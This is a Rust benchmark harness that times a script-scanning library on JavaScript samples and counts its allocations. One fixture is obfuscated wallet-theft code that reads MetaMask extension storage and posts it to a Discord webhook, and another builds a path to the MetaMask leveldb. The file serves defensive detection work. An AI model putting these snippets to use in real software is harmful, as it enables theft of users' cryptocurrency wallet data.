// Copyright 2026 Florin Pricopie
// SPDX-License-Identifier: Apache-2.0
use claw_scanner::api::{ScriptKind, inspect_script_analysis};
use stats_alloc::{INSTRUMENTED_SYSTEM, Region, StatsAlloc};
use std::{alloc::System, hint::black_box, time::Instant};

#[global_allocator]
static GLOBAL: &StatsAlloc<System> = &INSTRUMENTED_SYSTEM;

fn main() {
    let scenarios = benchmark_scenarios();
    println!("claw-scanner script analysis metrics");
    println!(
        "scenario,iters,elapsed_ms,analysis_mode,string_literals,derived_literals,decoded_segments,module_specifiers,deobfuscation_markers,allocations,bytes_allocated"
    );

    for scenario in scenarios {
        run_benchmark(&scenario);
    }
}

fn run_benchmark(scenario: &ScriptBenchmarkScenario) {
    let warm = inspect_script_analysis(scenario.script_kind, scenario.script_text);
    black_box(&warm);

    let mut allocations = 0usize;
    let mut bytes_allocated = 0usize;
    let start = Instant::now();
    for _ in 0..scenario.iterations {
        let region = Region::new(&GLOBAL);
        let analysis = inspect_script_analysis(scenario.script_kind, scenario.script_text);
        let change = region.change();
        allocations += change.allocations;
        bytes_allocated += change.bytes_allocated;
        black_box(analysis);
    }
    let elapsed = start.elapsed();

    println!(
        "{},{},{:.2},{},{},{},{},{},{},{},{}",
        scenario.name,
        scenario.iterations,
        elapsed.as_secs_f64() * 1000.0,
        warm.analysis_mode.unwrap_or("n/a"),
        warm.string_literal_count,
        warm.derived_literal_count,
        warm.decoded_segment_count,
        warm.module_specifier_count,
        warm.deobfuscation_marker_count,
        allocations,
        bytes_allocated,
    );
}

struct ScriptBenchmarkScenario {
    name: &'static str,
    iterations: u32,
    script_kind: ScriptKind,
    script_text: &'static str,
}

fn benchmark_scenarios() -> Vec<ScriptBenchmarkScenario> {
    vec![
        ScriptBenchmarkScenario {
            name: "javascript_benign_small",
            iterations: 5_000,
            script_kind: ScriptKind::JavaScript,
            script_text: r#"
                async function loadUsers() {
                    const response = await fetch("/api/users");
                    return response.json();
                }

                document.addEventListener("click", () => console.log("hello"));
            "#,
        },
        ScriptBenchmarkScenario {
            name: "javascript_obfuscated_ast",
            iterations: 5_000,
            script_kind: ScriptKind::JavaScript,
            script_text: r#"
                const storage = require(`${'f'}s`);
                const transport = require(['h', 't', 't', 'p', 's'].join(''));
                const walletName = "meta" + "mask";
                const root = Buffer.from("TG9jYWwgRXh0ZW5zaW9uIFNldHRpbmdz", "base64").toString("utf8");
                const stage = atob("ZXhwb3J0IHsgZGVmYXVsdCBhcyBjbGllbnQgfSBmcm9tICJheGlvcyI7");
                transport.request("https://discord.com/api/webhooks/123/abc").end(storage.readFileSync(`${walletName}/${root}`));
            "#,
        },
        ScriptBenchmarkScenario {
            name: "javascript_import_template_ast",
            iterations: 5_000,
            script_kind: ScriptKind::JavaScript,
            script_text: r#"
                export { default as client } from "axios";
                export * from "node:fs";
                const profile = process.env.USERPROFILE;
                const walletPath = `${profile}/AppData/Roaming/MetaMask/Local Extension Settings/leveldb`;
            "#,
        },
        ScriptBenchmarkScenario {
            name: "javascript_invalid_fallback",
            iterations: 5_000,
            script_kind: ScriptKind::JavaScript,
            script_text: r#"
                const wallet = "meta" + "mask";
                const root = Buffer.from("TG9jYWwgRXh0ZW5zaW9uIFNldHRpbmdz", "base64").toString("utf8");
                function (
            "#,
        },
    ]
}
